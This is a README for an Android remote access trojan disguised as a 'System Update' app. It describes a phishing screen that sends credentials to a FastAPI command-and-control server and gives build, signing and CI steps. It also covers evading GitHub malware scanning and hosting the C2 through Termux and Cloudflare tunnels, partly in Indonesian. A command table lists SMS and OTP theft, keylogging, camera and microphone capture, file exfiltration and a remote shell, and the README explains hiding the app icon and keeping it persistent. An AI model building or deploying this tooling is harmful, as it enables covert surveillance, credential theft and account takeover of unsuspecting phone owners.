# System Update (ANDRAT)

Android RAT + phishing lure + FastAPI C2. Runs on Android 8 through 15+.

## Tree

```
andrat/
├── app/
│   ├── build.gradle.kts          # C2_URL / SHARED_SECRET / lure fields from env
│   ├── proguard-rules.pro
│   └── src/main/
│       ├── AndroidManifest.xml
│       ├── java/com/sys/update/
│       │   ├── MainActivity.kt        # fake updater + permission flow + icon hiding
│       │   ├── LureActivity.kt        # phishing screen, creds -> C2
│       │   ├── RatService.kt          # foreground service, C2 poll loop
│       │   ├── C2.kt                  # HTTP client, AES-GCM result encryption
│       │   ├── Executor.kt            # command dispatcher
│       │   ├── KeylogService.kt       # accessibility keylog + screenshot
│       │   ├── NotifListener.kt       # notification capture
│       │   ├── SmsReceiver.kt         # incoming SMS / OTP push
│       │   ├── CameraCapture.kt       # headless CameraX capture
│       │   ├── Util.kt                # device info, location
│       │   ├── Watchdog.kt            # alarm-based restart
│       │   └── BootReceiver.kt
│       └── res/...
├── .github/workflows/build.yml   # builds + signs APK in CI
├── c2/
│   ├── server.py                 # FastAPI C2 + web admin panel
│   └── requirements.txt
└── README.md
```

## Build locally

Requirements: JDK 17, Android SDK (platform 35, build-tools), Gradle 8.9+.

```bash
cd andrat
gradle wrapper            # one-time, commit the wrapper
C2_URL="https://your-c2.example.com" \
SHARED_SECRET="a-long-random-string" \
KEYSTORE_FILE="$PWD/release.jks" \
KEYSTORE_PASSWORD="..." KEY_ALIAS="release" KEY_PASSWORD="..." \
./gradlew :app:assembleRelease
```

Output: `app/build/outputs/apk/release/app-release.apk`.

Without `KEYSTORE_FILE` the build produces an unsigned release APK.

Create a keystore once:

```bash
keytool -genkeypair -v -keystore release.jks -alias release \
  -keyalg RSA -keysize 2048 -validity 10000
base64 -w0 release.jks   # put in GitHub secret KEYSTORE_B64
```

## GitHub Actions

Secrets needed in the repo:

| Secret | Value |
|---|---|
| `KEYSTORE_B64` | base64 of release.jks |
| `KEYSTORE_PASSWORD` | keystore password |
| `KEY_ALIAS` | key alias |
| `KEY_PASSWORD` | key password |
| `SHARED_SECRET` | C2 shared secret |
| `C2_URL` | C2 base URL (used when no manual input) |

Trigger: `workflow_dispatch` (optional `c2_url` input) or push a `v*` tag.
The signed APK lands in the run artifacts.

Note: a repo containing RAT sources can be flagged and taken down by
GitHub's malware scanning. A private repo with a self-hosted runner is
more stable, and the artifact does not need to live in GitHub at all.

## C2 server

```bash
cd c2
pip install -r requirements.txt
C2_TOKEN="a-long-random-string" uvicorn server:app --host 0.0.0.0 --port 8000
```

Put it behind nginx/caddy with TLS. Panel: `https://your-domain/admin`.
The C2 token must equal `SHARED_SECRET` in the APK.

### Tanpa VPS: Termux + Cloudflare Tunnel

Semua bisa jalan di HP Android lewat Termux, tanpa VPS dan tanpa domain:

```bash
pkg install python openssl
pip install -r requirements.txt
curl -L -o $PREFIX/bin/cloudflared \
  https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-arm64
chmod +x $PREFIX/bin/cloudflared

cd c2
./start.sh          # mencetak URL https://xxx.trycloudflare.com
./stop.sh
```

Jalankan di dalam `tmux` supaya tetap hidup saat Termux ditutup, dan
`termux-wake-lock` supaya Android tidak membekukan prosesnya.

Catatan: URL quick tunnel berubah setiap restart, sementara `C2_URL`
dibekukan ke APK saat build. Setiap URL berubah: update secret
`C2_URL` di GitHub, rebuild, dan pasang ulang APK. Untuk URL tetap,
opsi berikutnya adalah Supabase/Firebase sebagai backend C2, atau
Cloudflare Tunnel bernama dengan domain sendiri.

## Commands

| name | args | result |
|---|---|---|
| `ping` | - | pong |
| `info` | - | device info |
| `sms` | `{"limit":300}` | SMS inbox |
| `contacts` | - | contacts |
| `calllog` | `{"limit":200}` | call history |
| `loc` | - | last known location |
| `ls` | `{"path":"/sdcard"}` | directory listing |
| `dl` | `{"path":"/sdcard/x.jpg"}` | uploads file to C2 |
| `shell` | `{"cmd":"id"}` | shell output (app uid, non-root) |
| `apps` | - | installed packages |
| `notif` | - | captured notifications |
| `keys` | - | captured keystrokes |
| `clip` | - | clipboard |
| `cam` | `{"facing":"front"}` | photo |
| `mic` | `{"sec":10}` | audio recording |
| `screen` | - | screenshot (accessibility, API 30+) |

Pushed automatically: `otp` / `sms_in` on every incoming SMS, `creds`
from the phishing screen.

## Android 13+ notes

- **Granular media**: on 13+ the app requests `READ_MEDIA_IMAGES`,
  `READ_MEDIA_AUDIO`, `READ_MEDIA_VIDEO` instead of `READ_EXTERNAL_STORAGE`.
  Broad file access still goes through `MANAGE_EXTERNAL_STORAGE`
  ("All files access") from the settings screen the app opens.
- **Restricted settings**: sideloaded apps cannot enable accessibility or
  notification access on Android 13+ until the user opens
  App info → ⋮ → "Allow restricted settings". The permission flow opens
  the app details screen first for exactly this step; press the button
  again afterwards to continue to the accessibility toggle.
- **Notifications**: `POST_NOTIFICATIONS` is requested at runtime on 13+.
  If it is denied the foreground service still runs, but its notification
  is hidden.
- **Foreground service types**: the service declares
  `dataSync|camera|microphone` and starts the sensor types while the
  activity is visible. Android 14+ blocks while-in-use permissions
  (camera, mic) from background services without the matching FGS type.
- **Android 15**: `dataSync` foreground services are capped at ~6h per
  24h. `RatService.onTimeout` re-arms the watchdog alarm and stops
  cleanly; the alarm restarts the service later.
- **Background location**: on 11+ `ACCESS_BACKGROUND_LOCATION` must be
  set to "Allow all the time" from the app's location permission screen.
  Without it `loc` falls back to a cached last-known fix.
- **Unknown sources**: installing the APK by hand requires
  "Install unknown apps" for the browser/file manager used.

## Notes

- The launcher icon is hidden after first launch (`LauncherAlias`).
  The app keeps running via foreground service, boot receiver and
  the 15-minute watchdog alarm.
- The accessibility service is required for keylog and screenshot.
  The notification listener is required for notification capture.
- `shell` runs as the app's uid, not root; on non-rooted devices you get
  what the app sandbox allows.
